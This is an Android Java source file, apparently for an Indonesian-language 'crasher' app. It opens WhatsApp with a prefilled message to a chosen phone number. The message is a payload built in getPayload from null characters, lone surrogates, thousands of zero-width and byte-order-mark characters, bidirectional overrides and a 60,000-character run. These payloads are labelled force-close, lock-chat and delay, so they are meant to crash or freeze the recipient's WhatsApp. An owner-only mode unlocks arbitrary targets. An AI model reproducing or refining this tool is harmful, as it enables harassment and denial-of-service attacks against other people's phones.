package com.langz.crasher;

import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.telephony.TelephonyManager;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.RadioGroup;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

public class MainActivity extends AppCompatActivity {
    private EditText etTarget;
    private RadioGroup rgFitur;
    private Button btnSendBug;
    private TextView tvStatus, tvMode;
    private SenderPrefs prefs;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main); // Ini manggil activity_main.xml

        prefs = new SenderPrefs(this);
        etTarget = findViewById(R.id.etTarget);
        rgFitur = findViewById(R.id.rgFitur);
        btnSendBug = findViewById(R.id.btnSendBug);
        tvStatus = findViewById(R.id.tvStatus);
        tvMode = findViewById(R.id.tvMode);

        String mode = prefs.getMode();
        boolean isOwner = prefs.isOwner();

        if (SenderPrefs.MODE_GLOBAL.equals(mode) && isOwner) {
            tvMode.setText("MODE: GLOBAL SENDER (" + prefs.getUsername() + ")");
            etTarget.setEnabled(true);
            etTarget.setHint("Masukkan nomor target (62xxx)");
        } else {
            tvMode.setText("MODE: PRIVATE SENDER (" + prefs.getUsername() + ")");
            etTarget.setEnabled(false);
            String ownNumber = getOwnNumber();
            etTarget.setText(ownNumber);
            etTarget.setHint("Nomor sendiri: " + ownNumber);
        }

        btnSendBug.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                String target = etTarget.getText().toString().trim();
                if (target.isEmpty()) {
                    tvStatus.setTextColor(0xFFFF0000);
                    tvStatus.setText("Nomor target kosong, anjir!");
                    return;
                }

                String fitur = "for_close";
                int selected = rgFitur.getCheckedRadioButtonId();
                if (selected == R.id.rbLockChat) fitur = "lock_chat";
                else if (selected == R.id.rbDelayInvisible) fitur = "delay_invisible";
                else if (selected == R.id.rbDelay) fitur = "delay";

                String payload = getPayload(fitur);
                String url = "https://wa.me/" + target + "?text=" + Uri.encode(payload);

                try {
                    Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
                    i.setPackage("com.whatsapp");
                    startActivity(i);
                    tvStatus.setTextColor(0xFF00FF00);
                    tvStatus.setText("BUKA WHATSAPP KE " + target + "\nFitur: " + fitur.toUpperCase());
                } catch (Exception e) {
                    try {
                        Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
                        startActivity(i);
                    } catch (Exception e2) {
                        tvStatus.setTextColor(0xFFFF0000);
                        tvStatus.setText("Gagal buka WhatsApp!");
                    }
                }
            }
        });
    }

    private String getOwnNumber() {
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
            String number = tm.getLine1Number();
            if (number != null && !number.isEmpty()) {
                if (number.startsWith("0")) return "62" + number.substring(1);
                if (number.startsWith("+62")) return number.substring(1);
                return number;
            }
        } catch (Exception e) {}
        return "62xxxxxxxxxx";
    }

    private String getPayload(String fitur) {
        switch (fitur) {
            case "for_close":
                return "\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\uD800\uD800\uD800\uD800\uFFFF\uFFFF\uFFFF\uFFFF" + repeat("\u200B", 3000) + repeat("\uFEFF", 3000) + "\u202E\u202D\u202C" + repeat("A", 5000);
            case "lock_chat":
                return "\u202E\u202D\u202C" + repeat("\u200B", 5000) + repeat("\uFEFF", 5000) + "\u0000\u0000\u0000\u0000" + repeat("\u2060", 3000);
            case "delay_invisible":
                return repeat("\u200B", 8000) + repeat("\uFEFF", 8000) + repeat("\u2060", 5000);
            case "delay":
                return repeat("A", 60000) + repeat("\u200B", 2000) + "\u0000\u0000\u0000\u0000";
            default:
                return "";
        }
    }

    private String repeat(String s, int n) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < n; i++) sb.append(s);
        return sb.toString();
    }
}
